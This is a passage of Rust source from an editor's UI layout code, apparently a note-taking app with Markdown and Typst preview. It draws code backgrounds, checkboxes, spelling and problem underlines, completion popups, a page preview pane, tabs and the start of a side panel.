    /// beside a quotation, rules, label chips and checkboxes; and the
    /// pictures of typeset pieces, where room was left for them.
    fn decorate(&mut self) {
        let (left, top) = (self.pane.body_left, self.text_top());
        let scale = self.scale;
        let margin = (10.0 * scale).round();
        let clip = self.body_clip();
        let edges = self
            .edges
            .map_or((0.0, 0.0), |(_, ascent, descent)| (ascent, descent));
        let mut room_at = None;
        self.late_quads.clear();
        // (A picture keeps within the text's own width, and a little over.)
        let clip = [
            clip[0],
            clip[1],
            clip[2].min(left + self.pane.text_width + margin),
            clip[3],
        ];
        for run in self.pane.body.layout_runs() {
            let Some(line) = self.pane.lines.get(run.line_i) else {
                continue;
            };
            if self
                .pane
                .room
                .as_ref()
                .is_some_and(|room| room.row == run.line_i)
            {
                room_at = Some((run.line_top, run.line_height));
                continue;
            }
            let rendered = line.map.is_some();
            let (y, h) = (top + run.line_top, run.line_height);
            let across = |color: Rgba, y: f32, h: f32| Quad {
                x: left - margin,
                y,
                w: self.pane.text_width + 2.0 * margin,
                h,
                color,
            };
            match line.kind {
                LineKind::Code | LineKind::Fence => {
                    self.quads.push(across(self.theme.code_background, y, h))
                }
                // What code printed: marked off down its side, not boxed
                // like the code.
                LineKind::Printed => {
                    self.quads.push(Quad {
                        x: left - margin,
                        y,
                        w: (2.0 * scale).round(),
                        h,
                        color: self.theme.rule,
                    });
                }
                LineKind::Quote if rendered => {
                    // In the margin, clear of where a wrapped line's later
                    // rows begin.
                    let w = (3.0 * scale).round();
                    self.quads.push(Quad {
                        x: left - margin,
                        y,
                        w,
                        h,
                        color: self.theme.rule,
                    });
                }
                LineKind::Rule if rendered => {
                    let thickness = scale.round().max(1.0);
                    self.quads.push(Quad {
                        x: left,
                        y: (y + h / 2.0).round(),
                        w: self.pane.text_width,
                        h: thickness,
                        color: self.theme.rule,
                    });
                }
                _ => {}
            }

            let extent = |bytes: &Range<usize>| -> Option<(f32, f32)> {
                let mut glyphs = run
                    .glyphs
                    .iter()
                    .filter(|g| g.start >= bytes.start && g.end <= bytes.end);
                let first = glyphs.next()?;
                let (l, r) = glyphs.fold((first.x, first.x + first.w), |(l, r), g| {
                    (l.min(g.x), r.max(g.x + g.w))
                });
                Some((l, r - l))
            };
            for embed in &line.embeds {
                let Some(room) = &embed.shown else { continue };
                let Some(picture) = self.picture_of(&embed.piece) else {
                    continue;
                };
                let (pw, ph) = (picture.width as f32, picture.height as f32);
                let (x, y) = match line.kind {
                    // A block: math in the middle of the column, anything
                    // else from its left edge.
                    LineKind::Picture { .. } => {
                        let centred = matches!(embed.piece, Typeset::Display(_));
                        let across = if centred {
                            ((self.pane.text_width - pw) / 2.0).max(0.0)
                        } else {
                            0.0
                        };
                        (left + across, y + (h - ph) / 2.0)
                    }
                    // In a line of text: on the text's baseline. It is drawn
                    // once, on the row its room starts on: a room too wide
                    // for a row runs on to the next, and the picture is
                    // not drawn again there over what is written.
                    _ => {
                        let starts = |g: &&glyphon::LayoutGlyph| g.start == room.start;
                        let Some(first) = run.glyphs.iter().find(starts) else {
                            continue;
                        };
                        let Some((x, w)) = extent(room) else { continue };
                        let whole = run.glyphs.iter().any(|g| g.end == room.end);
                        let across = match whole {
                            true => x + (w - pw) / 2.0,
                            false => first.x,
                        };
                        let baseline = picture.baseline.unwrap_or((ph + edges.0 - edges.1) / 2.0);
                        (left + across, top + run.line_y - baseline)
                    }
                };
                self.images.push(Image {
                    picture,
                    x: x.round(),
                    y: y.round(),
                    clip,
                });
            }

            let inset = (h * 0.12).round();
            for bytes in &line.code {
                if let Some((x, w)) = extent(bytes) {
                    self.quads.push(Quad {
                        x: left + x - 2.0 * scale,
                        y: y + inset,
                        w: w + 4.0 * scale,
                        h: h - 2.0 * inset,
                        color: self.theme.code_background,
                    });
                }
            }
            for (bytes, color) in &line.labels {
                if let Some((x, w)) = extent(bytes) {
                    let pad = if line.kind == LineKind::FrontLabels && rendered {
                        0.0
                    } else {
                        3.0 * scale
                    };
                    round_quad(
                        &mut self.quads,
                        &mut self.rounds,
                        Quad {
                            x: left + x - pad,
                            y: y + inset,
                            w: w + 2.0 * pad,
                            h: h - 2.0 * inset,
                            color: self.theme.labels[*color as usize % self.theme.labels.len()].1,
                        },
                        (4.0 * scale).round(),
                    );
                }
            }
            // A line through what is struck out, at the middle of its small
            // letters.
            for bytes in &line.struck {
                if let Some((x, w)) = extent(bytes) {
                    let thick = scale.round().max(1.0);
                    self.quads.push(Quad {
                        x: left + x,
                        y: (top + run.line_y - edges.0 * 0.3).round(),
                        w,
                        h: thick,
                        color: self.theme.dim,
                    });
                }
            }
            if let (Some(bytes), LineKind::Task { checked }) = (&line.checkbox, line.kind)
                && let Some((x, w)) = extent(bytes)
            {
                // A square box, outlined; filled in when the task is done.
                let size = (h.min(self.line_px()) * 0.5).min(w).round();
                let (bx, by) = (
                    (left + x + (w - size) / 2.0).round(),
                    (y + (h - size) / 2.0).round(),
                );
                let stroke = (1.5 * scale).round().max(1.0);
                let outline = if checked {
                    self.theme.accent
                } else {
                    self.theme.dim
                };
                self.late_quads.push(Quad {
                    x: bx,
                    y: by,
                    w: size,
                    h: size,
                    color: outline,
                });
                self.late_quads.push(Quad {
                    x: bx + stroke,
                    y: by + stroke,
                    w: size - 2.0 * stroke,
                    h: size - 2.0 * stroke,
                    color: self.theme.background,
                });
                if checked {
                    let gap = stroke * 2.0;
                    self.late_quads.push(Quad {
                        x: bx + gap,
                        y: by + gap,
                        w: size - 2.0 * gap,
                        h: size - 2.0 * gap,
                        color: self.theme.accent,
                    });
                }
            }
        }
        self.fill_room(room_at);
    }

    /// How much is left clear above and below a page of output, in its
    /// row.
    fn page_gap(&self) -> f32 {
        (self.line_px() * 0.3).round()
    }

    /// Say where the rooms of pages of output are in this pane, for what
    /// shows the pages there ([`Ui::pages`]); and mark each room, which is
    /// what there is to see of a page while it is out of sight, or is not
    /// there yet.
    fn place_pages(&mut self, note: &str, keys: bool) {
        if self.pane.pages.is_empty() {
            return;
        }
        let (left, top) = (self.pane.body_left, self.text_top());
        let (clip, gap) = (self.body_clip(), self.page_gap());
        // (As wide as a block of code is drawn: the text's width, and the
        // margin a block has either side of it.)
        let margin = (10.0 * self.scale).round();
        let mut rooms: Vec<(String, u64, Rect)> = Vec::new();
        for run in self.pane.body.layout_runs() {
            let of = |(row, ..): &&(usize, String, u64)| *row == run.line_i;
            let Some((_, page, made)) = self.pane.pages.iter().find(of) else {
                continue;
            };
            let room = [
                left - margin,
                top + run.line_top + gap,
                left + self.pane.text_width + margin,
                top + run.line_top + run.line_height - gap,
            ];
            rooms.push((page.clone(), *made, room));
        }
        for (page, run, room) in rooms {
            if let Some(quad) = clipped_quad(room, clip) {
                let color = self.theme.code_background;
                let radius = (4.0 * self.scale).round();
                round_quad(
                    &mut self.quads,
                    &mut self.rounds,
                    Quad { color, ..quad },
                    radius,
                );
            }
            let said = self.page_heights.get(&(page.clone(), self.pane.side));
            let scrolls = web::scrolls(said.copied(), self.scale, room[3] - room[1]);
            self.pages.places.push(web::Place {
                note: note.to_owned(),
                page,
                run,
                pane: self.pane.side,
                keys,
                room,
                clip,
                scrolls,
            });
        }
    }

    /// What the last layout has to say of pages of output: where each one
    /// in view belongs, and what there is over them.
    pub fn pages(&self) -> &web::Frame {
        &self.pages
    }

    /// A page of output, in a pane, says how tall it is, in its own
    /// pixels: its room is made that tall at the next layout. Returns
    /// whether that is news.
    pub fn set_page_height(&mut self, page: &str, pane: usize, tall: f32) -> bool {
        let was = self.page_heights.insert((page.to_owned(), pane), tall);
        let news = was != Some(tall);
        if news {
            self.pages_version += 1;
        }
        news
    }

    /// How a page of output is to look where it does not say for itself:
    /// as a block of code does in the note, in the note's colours and at
    /// the size of its text.
    pub fn page_look(&self) -> web::Look {
        let theme = &self.theme;
        let plain = |Rgba(red, green, blue, _): Rgba| [red, green, blue];
        web::Look {
            light: self.is_light(),
            background: plain(theme.code_background),
            text: plain(theme.text),
            accent: plain(theme.accent),
            rule: plain(theme.rule),
            band: plain(mixed(theme.code_background, theme.text, 0.06)),
            size: self.font_size,
        }
    }

    /// Draw what is in the room under the piece being edited: its picture,
    /// or why it has none, on a panel that marks it as a look at the piece
    /// and not part of the note. `at` is where the room's row is.
    fn fill_room(&mut self, at: Option<(f32, f32)>) {
        let clip = self.body_clip();
        let text_top = self.text_top();
        let (Some(room), Some((row_top, row_height))) = (self.pane.room.as_mut(), at) else {
            return;
        };
        let scale = self.scale;
        let inner = (8.0 * scale).round();
        let border = scale.round().max(1.0);
        let content = match (&room.picture, &room.message) {
            (Some(picture), _) => (picture.width as f32, picture.height as f32),
            (None, Some((buffer, _))) => {
                let mut size = (0.0f32, 0.0f32);
                for run in buffer.layout_runs() {
                    size = (size.0.max(run.line_w), size.1 + run.line_height);
                }
                size
            }
            (None, None) => return,
        };
        let (w, h) = (
            (content.0 + 2.0 * inner).min(self.pane.text_width),
            content.1 + 2.0 * inner,
        );
        let across = if room.centred {
            ((self.pane.text_width - w) / 2.0).max(0.0)
        } else {
            0.0
        };
        let x = (self.pane.body_left + across).round();
        let y = (text_top + row_top + (row_height - h) / 2.0).round();
        self.quads.push(Quad {
            x: x - border,
            y: y - border,
            w: w + 2.0 * border,
            h: h + 2.0 * border,
            color: self.theme.panel_border,
        });
        self.quads.push(Quad {
            x,
            y,
            w,
            h,
            color: self.theme.panel,
        });
        let inside = [
            x.max(clip[0]),
            y.max(clip[1]),
            (x + w).min(clip[2]),
            (y + h).min(clip[3]),
        ];
        if let Some(picture) = &room.picture {
            self.images.push(Image {
                picture: picture.clone(),
                x: x + inner,
                y: y + inner,
                clip: inside,
            });
        } else if let Some((_, placed)) = &mut room.message {
            *placed = Placed {
                x: x + inner,
                y: y + inner,
                clip: inside,
            };
        }
    }

    /// A dotted line under each misspelled word on screen. `typing` is the
    /// row and byte the cursor is at while text is being typed, where a word
    /// is not marked until it is finished.
    fn mark_spelling(&mut self, speller: &Speller, typing: Option<(usize, usize)>) {
        let wrong: Vec<Vec<Range<usize>>> = self
            .pane
            .lines
            .iter()
            .enumerate()
            .map(|(row, line)| {
                let mut words = speller.misspelled(line);
                if let Some((at_row, at)) = typing
                    && at_row == row
                {
                    words.retain(|word| !(word.start..=word.end).contains(&at));
                }
                words
            })
            .collect();
        let (left, top, scale) = (self.pane.body_left, self.text_top(), self.scale);
        let dot = (2.0 * scale).round();
        let thick = (1.5 * scale).round().max(1.0);
        for run in self.pane.body.layout_runs() {
            let Some(words) = wrong.get(run.line_i) else {
                continue;
            };
            for word in words {
                let (from, to) = (
                    Cursor::new(run.line_i, word.start),
                    Cursor::new(run.line_i, word.end),
                );
                for (x, w) in run.highlight(from, to) {
                    let y = (top + run.line_y + 2.0 * scale).round();
                    let mut along = 0.0;
                    while along < w {
                        self.quads.push(Quad {
                            x: (left + x + along).round(),
                            y,
                            w: dot.min(w - along),
                            h: thick,
                            color: self.theme.misspelled,
                        });
                        along += 2.0 * dot;
                    }
                }
            }
        }
    }

    /// Where on screen a stretch of a line of the note is: its row, and the
    /// bytes of what the row shows.
    fn shown_bytes(&self, line: usize, columns: Range<usize>) -> Option<(usize, Range<usize>)> {
        let row = self
            .row_of(line)
            .filter(|row| *row < self.pane.lines.len())?;
        let shown = &self.pane.lines[row];
        let columns = shown.display_columns(columns)?;
        let start = char_to_byte(&shown.text, columns.start);
        Some((row, start..char_to_byte(&shown.text, columns.end)))
    }

    /// A line under each thing found wrong that is on screen: one colour
    /// under what will not run or cannot be typeset, another under what only
    /// looks wrong. `typst_note` is the note's path if it is a Typst note,
    /// whose own compiler has things to say of it.
    fn mark_problems(&mut self, problems: &[Problem], typst_note: Option<&str>) {
        // Each as a row, the bytes of it, and whether it is only a warning.
        let mut marks: Vec<(usize, Range<usize>, bool)> = Vec::new();
        for problem in problems {
            if let Some((row, bytes)) = self.shown_bytes(problem.line, problem.columns.clone()) {
                marks.push((row, bytes, problem.warning));
            }
        }
        // Math, pictures and Typst that could not be typeset, where they are
        // written.
        for (row, line) in self.pane.lines.iter().enumerate() {
            if self.line_of(row).is_none() {
                continue;
            }
            for embed in &line.embeds {
                let made = self.renderer.piece(&self.piece(&embed.piece), &self.look());
                if !matches!(made, Some(Outcome::Failed(_))) {
                    continue;
                }
                if let Some(columns) = line.display_columns(embed.source.clone()) {
                    let start = char_to_byte(&line.text, columns.start);
                    marks.push((row, start..char_to_byte(&line.text, columns.end), false));
                }
            }
        }
        if let Some(preview) = typst_note.and_then(|path| self.renderer.preview(path)) {
            for problem in &preview.problems {
                let Some((line, column)) = problem.at else {
                    continue;
                };
                if let Some((row, bytes)) = self.shown_bytes(line, column..usize::MAX) {
                    marks.push((row, bytes, problem.warning));
                }
            }
        }
        if marks.is_empty() {
            return;
        }
        let (left, top, scale) = (self.pane.body_left, self.text_top(), self.scale);
        let thick = (1.5 * scale).round().max(1.0);
        let least = ADVANCE_EM * self.font_px() * 0.5;
        for run in self.pane.body.layout_runs() {
            for (_, bytes, warning) in marks.iter().filter(|(row, ..)| *row == run.line_i) {
                let (from, to) = (
                    Cursor::new(run.line_i, bytes.start),
                    Cursor::new(run.line_i, bytes.end),
                );
                for (x, w) in run.highlight(from, to) {
                    self.quads.push(Quad {
                        x: (left + x).round(),
                        y: (top + run.line_y + 2.0 * scale).round(),
                        w: w.max(least),
                        h: thick,
                        color: match warning {
                            true => self.theme.warning,
                            false => self.theme.error,
                        },
                    });
                }
            }
        }
    }

    /// A bar in the margin beside the lines that another writer has lately
    /// changed.
    fn mark_others(&mut self, others: &[(usize, usize)]) {
        let (left, top, scale) = (self.pane.body_left, self.text_top(), self.scale);
        let x = (left - 16.0 * scale).round();
        for run in self.pane.body.layout_runs() {
            let Some(line) = self.line_of(run.line_i) else {
                continue;
            };
            if others
                .iter()
                .any(|(first, last)| (*first..=*last).contains(&line))
            {
                self.quads.push(Quad {
                    x,
                    y: top + run.line_top,
                    w: (3.0 * scale).round(),
                    h: run.line_height,
                    color: self.theme.mode_visual,
                });
            }
        }
    }

    /// What could be typed next, listed under where it would go.
    fn layout_completion(
        &mut self,
        fonts: &mut FontSystem,
        completion: Option<&Completion>,
        editor: &Editor,
    ) {
        let Some(completion) = completion else { return };
        let Some(row) = self.row_of(completion.line) else {
            return;
        };
        let byte = byte_offset(editor.rope(), completion.line, completion.start);
        let Some(caret) = self.caret(row, byte) else {
            return;
        };

        let scale = self.scale;
        let inner = (8.0 * scale).round();
        let border = scale.round().max(1.0);
        let row_height = (self.small_line_px() + 4.0 * scale).round();
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let metrics = Metrics::new(self.small_px(), row_height);

        // Each on a line: the thing, then what it is.
        let widest = completion
            .items
            .iter()
            .map(|item| item.label.chars().count())
            .max()
            .unwrap_or(0);
        let lines: Vec<BufferLine> = completion
            .items
            .iter()
            .map(|item| {
                let padding = " ".repeat(widest - item.label.chars().count() + 2);
                let text = format!("{}{padding}{}", item.label, item.hint);
                let label = item.label.len();
                let spans = [
                    (0..label, self.theme.text),
                    (label..text.len(), self.theme.dim),
                ];
                styled_line(text, &attrs, &spans)
            })
            .collect();
        let mut list = Buffer::new(fonts, metrics);
        set_lines(&mut list, fonts, metrics, None, Wrap::None, lines);
        let width = list
            .layout_runs()
            .map(|run| run.line_w)
            .fold(0.0f32, f32::max)
            + 2.0 * inner;
        let height = completion.items.len() as f32 * row_height + inner;

        // Under the line being typed on, or over it where there is no room.
        let clip = self.body_clip();
        let below = self.text_top() + caret.top + caret.height + 2.0 * scale;
        let y = if below + height <= self.body_top + self.body_height {
            below
        } else {
            self.text_top() + caret.top - height - 2.0 * scale
        }
        .round();
        let x = (self.pane.body_left + caret.x - inner)
            .min(clip[2] - width - inner)
            .max(clip[0])
            .round();
        self.float_quads.push(Quad {
            x: x - border,
            y: y - border,
            w: width + 2.0 * border,
            h: height + 2.0 * border,
            color: self.theme.panel_border,
        });
        self.float_quads.push(Quad {
            x,
            y,
            w: width,
            h: height,
            color: self.theme.panel,
        });
        self.float_quads.push(Quad {
            x,
            y: y + inner / 2.0 + completion.selected as f32 * row_height - scale,
            w: width,
            h: row_height,
            color: self.theme.panel_selected,
        });
        let placed = Placed {
            x: x + inner,
            y: y + inner / 2.0,
            clip: [x, y, x + width, y + height],
        };
        self.float_text.push((list, placed));
    }

    /// The typeset pages of a Typst note, beside its source.
    fn layout_preview(
        &mut self,
        fonts: &mut FontSystem,
        editor: &Editor,
        path: &str,
        status_height: f32,
    ) {
        self.preview_places.clear();
        if self.preview_width <= 0.0 {
            return;
        }
        let (paper, panel, edge, accent, warning, dim) = (
            self.theme.paper,
            self.theme.status_background,
            self.theme.panel_border,
            self.theme.accent,
            self.theme.warning,
            self.theme.dim,
        );
        let scale = self.scale;
        let top = self.tab_bar_height;
        let height = self.height - top - status_height;
        let (left, width) = (self.preview_left, self.preview_width);
        let border = scale.round().max(1.0);
        self.quads.push(Quad {
            x: left,
            y: top,
            w: width,
            h: height,
            color: panel,
        });
        self.quads.push(Quad {
            x: left,
            y: top,
            w: border,
            h: height,
            color: edge,
        });

        // Keep the renderer up with the text and the cursor.
        let rope = editor.rope();
        let cursor = rope.char_to_byte(editor.cursor().min(rope.len_chars()));
        self.renderer
            .show(path, editor.revision(), Some(cursor), || editor.text());
        if self.preview_path != path {
            self.preview_path = path.to_owned();
            self.preview_pages.clear();
            self.preview_followed = None;
            self.preview_scroll = 0.0;
        }
        // A cursor that a click on a page put where it is, is where the
        // click was: the pages are left as they are while it stays there.
        if self.preview_held != Some(editor.cursor()) {
            self.preview_held = None;
        }

        let pad = (16.0 * scale).round();
        let gap = (12.0 * scale).round();
        let page_width = (width - 2.0 * pad).max(16.0);
        let clip = [left + border, top, left + width, top + height];
        let mut message = None;
        match self.renderer.preview(path) {
            None => message = Some(("Typesetting\u{2026}".to_owned(), dim)),
            Some(preview) => {
                // Each page fills the pane's width: pixels to the point, and
                // height in pixels.
                let pages: Vec<(f32, f32)> = preview
                    .pages
                    .iter()
                    .map(|page| {
                        let pixels_per_pt = page_width / page.width_pt.max(1.0);
                        (pixels_per_pt, (page.height_pt * pixels_per_pt).round())
                    })
                    .collect();
                let offset =
                    |index: usize| gap + pages[..index].iter().map(|(_, h)| h + gap).sum::<f32>();
                let total = offset(pages.len());

                // Follow the cursor: when the text under it moves to another
                // place on the pages, bring that place into view.
                let place = preview.cursor.filter(|place| place.page < pages.len());
                let followed = place.map(|place| (place.page, place.y_pt.round() as i32));
                if followed.is_some() && followed != self.preview_followed {
                    self.preview_followed = followed;
                    if let Some(place) = place.filter(|_| self.preview_held.is_none()) {
                        let at = offset(place.page) + place.y_pt * pages[place.page].0;
                        let seen = self.preview_scroll + height * 0.12
                            ..self.preview_scroll + height * 0.85;
                        if !seen.contains(&at) {
                            self.preview_scroll = at - height * 0.35;
                        }
                    }
                }
                self.preview_scroll = self
                    .preview_scroll
                    .clamp(0.0, (total - height).max(0.0))
                    .round();

                let x = (left + pad).round();
                for (index, &(pixels_per_pt, page_height)) in pages.iter().enumerate() {
                    let y = (top + offset(index) - self.preview_scroll).round();
                    if y + page_height < top || y > top + height {
                        continue;
                    }
                    self.preview_places.push(PagePlace {
                        page: index,
                        x,
                        y,
                        pixels_per_pt,
                        seen: [
                            x,
                            y.max(top),
                            x + page_width,
                            (y + page_height).min(top + height),
                        ],
                    });
                    // The page as it is now if that has been drawn, and
                    // until then as it last was, so that typing does not
                    // make it flicker.
                    let fresh = self.renderer.page(path, index, pixels_per_pt);
                    if let Some(picture) = &fresh {
                        self.preview_pages.insert(index, picture.clone());
                    }
                    match fresh.or_else(|| self.preview_pages.get(&index).cloned()) {
                        Some(picture) => self.images.push(Image {
                            picture,
                            x,
                            y,
                            clip,
                        }),
                        None => self.quads.push(Quad {
                            x,
                            y,
                            w: page_width,
                            h: page_height,
                            color: paper,
                        }),
                    }
                    // A mark in the margin beside where the cursor's text is.
                    if let Some(place) = place.filter(|place| place.page == index) {
                        let mark = (12.0 * pixels_per_pt).round();
                        self.float_quads.push(Quad {
                            x: x - (7.0 * scale).round(),
                            y: (y + place.y_pt * pixels_per_pt - mark * 0.8)
                                .round()
                                .clamp(top, top + height - mark),
                            w: (3.0 * scale).round(),
                            h: mark,
                            color: accent,
                        });
                    }
                }
                self.preview_pages.retain(|index, _| *index < pages.len());

                if let Some(package) = preview.fetching.first() {
                    // (Not an error: the pages are typeset when it is here.)
                    message = Some((fetching(package), dim));
                } else if let Some(problem) =
                    preview.problems.iter().find(|problem| !problem.warning)
                {
                    let place = problem
                        .at
                        .map_or(String::new(), |(line, _)| format!("line {}: ", line + 1));
                    let hint = problem
                        .hints
                        .first()
                        .map_or(String::new(), |hint| format!(" ({hint})"));
                    message = Some((format!("{place}{}{hint}", problem.message), warning));
                } else if pages.is_empty() {
                    message = Some(("Nothing to show yet".to_owned(), dim));
                }
            }
        }

        // What there is to say goes in a strip along the bottom of the pane.
        if let Some((text, color)) = message {
            let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
            let metrics = Metrics::new(self.small_px(), self.small_line_px());
            let spans = [(0..text.len(), color)];
            let mut buffer = Buffer::new(fonts, metrics);
            let inner = (10.0 * scale).round();
            set_lines(
                &mut buffer,
                fonts,
                metrics,
                Some(width - 2.0 * inner),
                Wrap::WordOrGlyph,
                vec![styled_line(text, &attrs, &spans)],
            );
            let tall = buffer.layout_runs().map(|run| run.line_height).sum::<f32>() + 2.0 * inner;
            let y = top + height - tall;
            self.float_quads.push(Quad {
                x: left + border,
                y,
                w: width - border,
                h: tall,
                color: self.theme.panel,
            });
            self.float_quads.push(Quad {
                x: left + border,
                y,
                w: width - border,
                h: border,
                color: edge,
            });
            self.float_text.push((
                buffer,
                Placed {
                    x: left + inner,
                    y: y + inner,
                    clip,
                },
            ));
        }
    }

    /// Where the cursor is drawn, relative to the body's origin. The
    /// cursor's line is always shown as source, so its columns are the
    /// text's own.
    fn caret(&self, row: usize, byte: usize) -> Option<Caret> {
        let cursor = Cursor::new(row, byte);
        let mut past_end = None;
        for run in self.pane.body.layout_runs() {
            if run.line_i != row {
                continue;
            }
            let Some(x) = run.cursor_position(&cursor) else {
                continue;
            };
            let glyph = run.glyphs.iter().find(|g| g.start <= byte && byte < g.end);
            let caret = Caret {
                x,
                top: run.line_top,
                height: run.line_height,
                baseline: run.line_y,
                glyph_width: glyph.map(|g| g.w),
            };
            if glyph.is_some() {
                return Some(caret);
            }
            // Past the end of this visual row; a later row may hold the
            // character itself (at a wrap point), so keep looking.
            past_end = Some(caret);
        }
        past_end
    }

    /// The byte in a displayed line that shows a source column, or the next
    /// shown one after it.
    fn display_byte(&self, row: usize, source_column: usize) -> usize {
        let Some(line) = self.pane.lines.get(row) else {
            return 0;
        };
        let column = match &line.map {
            None => source_column,
            Some(map) => map
                .iter()
                .position(|&source| source as usize >= source_column)
                .unwrap_or(map.len()),
        };
        char_to_byte(&line.text, column)
    }

    /// Rectangles behind a range of text: a selection or a search match.
    /// A selection (`whole_lines`) also shows on lines with no text of their
    /// own to colour: empty ones, and those that are a picture.
    fn range_quads(
        &mut self,
        rope: &Rope,
        start: usize,
        end: usize,
        color: Rgba,
        whole_lines: bool,
    ) {
        let locate = |pos: usize| {
            let line = rope.char_to_line(pos.min(rope.len_chars()));
            (line, pos - line_start(rope, line))
        };
        let (start_line, start_col) = locate(start);
        let (end_line, end_col) = locate(end);
        let sliver = ADVANCE_EM * self.font_px() * 0.5;

        // A match that is entirely inside hidden markup has nothing to show.
        if start_line == end_line
            && end_col > start_col
            && let Some(line) = self
                .row_of(start_line)
                .and_then(|row| self.pane.lines.get(row))
            && line.display_columns(start_col..end_col).is_none()
        {
            return;
        }

        let mut quads = Vec::new();
        for run in self.pane.body.layout_runs() {
            let Some(line) = self.line_of(run.line_i) else {
                continue;
            };
            if line < start_line || line > end_line {
                continue;
            }
            let band = |w: f32| Quad {
                x: self.pane.body_left,
                y: self.text_top() + run.line_top,
                w,
                h: run.line_height,
                color,
            };
            // A picture standing for a whole block is selected whole.
            let kind = self.pane.lines.get(run.line_i).map(|shown| shown.kind);
            if whole_lines && matches!(kind, Some(LineKind::Picture { .. })) {
                quads.push(band(self.pane.text_width));
                continue;
            }
            // Only the first and last lines are partly covered.
            let from = if line == start_line {
                self.display_byte(run.line_i, start_col)
            } else {
                0
            };
            let to = if line == end_line {
                self.display_byte(run.line_i, end_col)
            } else {
                usize::MAX
            };
            let mut any = false;
            for (x, w) in run.highlight(Cursor::new(run.line_i, from), Cursor::new(run.line_i, to))
            {
                any = true;
                quads.push(Quad {
                    x: self.pane.body_left + x,
                    ..band(w)
                });
            }
            // Show that an empty line (or a line break) is selected too.
            if whole_lines && !any && run.glyphs.is_empty() && line < end_line {
                quads.push(band(sliver));
            }
        }
        self.quads.extend(quads);
    }

    /// The row of tabs. The tab that the pane with the keys shows is
    /// marked, and more faintly the one the other pane shows, where there
    /// are two panes.
    fn layout_tabs(
        &mut self,
        fonts: &mut FontSystem,
        tabs: &[String],
        (active, beside): (usize, Option<usize>),
        pad: f32,
    ) {
        if self.tab_bar_height == 0.0 {
            set_lines(
                &mut self.tabs,
                fonts,
                Metrics::new(13.0, 18.0),
                None,
                Wrap::None,
                Vec::new(),
            );
            return;
        }
        let height = self.tab_bar_height;
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));

        // All tabs are one line of text; each tab is a stretch of it.
        let mut text = String::new();
        let mut spans = Vec::new();
        let mut ranges = Vec::new();
        for (index, name) in tabs.iter().enumerate() {
            let start = text.len();
            text.push_str(&format!("  {name}  "));
            let color = if index == active {
                self.theme.text
            } else {
                self.theme.dim
            };
            spans.push((start..text.len(), color));
            ranges.push(start..text.len());
        }
        let metrics = Metrics::new(self.small_px(), self.small_line_px());
        let line = styled_line(text, &attrs, &spans);
        set_lines(&mut self.tabs, fonts, metrics, None, Wrap::None, vec![line]);

        self.quads.push(Quad {
            x: 0.0,
            y: 0.0,
            w: self.width,
            h: height,
            color: self.theme.status_background,
        });
        // The tabs stop short of the window's own buttons; and where there
        // are more than fit, they move along until the one shown is in view.
        let buttons = match self.chrome {
            Some(_) => 3.0 * self.frame_button_px(),
            None => 0.0,
        };
        self.tabs_right = (self.width - buttons).max(0.0);
        let start = (pad * 0.5).round();
        let shown = ranges.get(active).cloned();
        let end = shown
            .and_then(|range| span_extent(&self.tabs, range))
            .map_or(0.0, |(x, w)| x + w);
        let along = (start + end + start - self.tabs_right).max(0.0).round();
        let origin = start - along;
        self.tabs_x = origin;
        for (index, range) in ranges.into_iter().enumerate() {
            let Some((x, w)) = span_extent(&self.tabs, range) else {
                continue;
            };
            let rect = [
                (origin + x).max(0.0),
                0.0,
                (origin + x + w).min(self.tabs_right),
                height,
            ];
            if rect[2] <= rect[0] {
                continue;
            }
            let (x, w) = (rect[0], rect[2] - rect[0]);
            if index == active {
                // The active tab is cut out of the bar and topped with a line.
                self.quads.push(Quad {
                    x,
                    y: 0.0,
                    w,
                    h: height,
                    color: self.theme.background,
                });
                self.quads.push(Quad {
                    x,
                    y: 0.0,
                    w,
                    h: (2.0 * self.scale).round(),
                    color: self.theme.accent,
                });
            } else if beside == Some(index) {
                // The other pane's: cut out of the bar too, with a line
                // that does not say the keys are there.
                self.quads.push(Quad {
                    x,
                    y: 0.0,
                    w,
                    h: height,
                    color: self.theme.background,
                });
                self.quads.push(Quad {
                    x,
                    y: 0.0,
                    w,
                    h: (2.0 * self.scale).round(),
                    color: self.theme.dim,
                });
            } else if self.pointed(&rect) {
                self.quads.push(Quad {
                    x,
                    y: 0.0,
                    w,
                    h: height,
                    color: self.theme.panel,
                });
            }
            self.chrome_targets.push((rect, Target::Tab(index)));
        }
    }

    /// The side panel: buttons for what is done most, then the note's
    /// outline and labels, what links to it, and the vault's notes, each
    /// under a heading of its own. Everything in it can be clicked.
    #[allow(clippy::too_many_arguments)]
    fn layout_side(
        &mut self,
        fonts: &mut FontSystem,
        panel: Option<&Panel>,
        outline: &[Heading],
        labels: &[String],
        path: &str,
        cursor_line: usize,
        status_height: f32,
    ) {
        let small = Metrics::new(13.0, 18.0);
        let Some(panel) = panel else {
            set_lines(&mut self.side, fonts, small, None, Wrap::None, Vec::new());
            set_lines(
                &mut self.side_tools,
                fonts,
                small,
                None,
                Wrap::None,
                Vec::new(),
            );
            return;
        };
        let scale = self.scale;
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let bold = attrs.clone().weight(Weight::BOLD);
        let (top, width) = (self.tab_bar_height, self.side_width);
        let height = self.height - top - status_height;
        let border = scale.round().max(1.0);
        let inner = (12.0 * scale).round();
        let cell = ADVANCE_EM * self.small_px();
        let row = (self.small_line_px() + 5.0 * scale).round();
        let metrics = Metrics::new(self.small_px(), row);
        self.quads.push(Quad {
            x: 0.0,
            y: top,
            w: width,
            h: height,
            color: self.theme.status_background,
        });

        // Along the top, what is done most: one click each. Notes are named;
        // the settings are a gear, which needs no name. Where the panel is
        // too narrow for the names, pictures do (if there are pictures),
        // and what still does not fit is left out rather than run over.
        let pictures = icon_font().is_some();
        let named = [
            (if pictures { "New" } else { "+ New" }, Command::NewNote),
            ("Notes", Command::ManageNotes),
        ];
        let said = |name: &str, command: Command, bare: bool| {
            let picture = iconed(command.icon());
            match bare {
                true => picture.trim_end().to_owned(),
                false => format!("{picture}{name}"),
            }
        };
        let mut tries: Vec<Vec<(String, Command)>> = Vec::new();
        tries.push(
            named
                .map(|(name, command)| (said(name, command, false), command))
                .to_vec(),
        );
        if pictures {
            tries.push(
                named
                    .map(|(name, command)| (said(name, command, true), command))
                    .to_vec(),
            );
        }
        tries.push(Vec::new());
        let gear = (3.0 * cell).round();
        let edge = width - border - (4.0 * scale).round();
        let tools_top = (top + inner * 0.8).round();
        let round = (5.0 * scale).round();
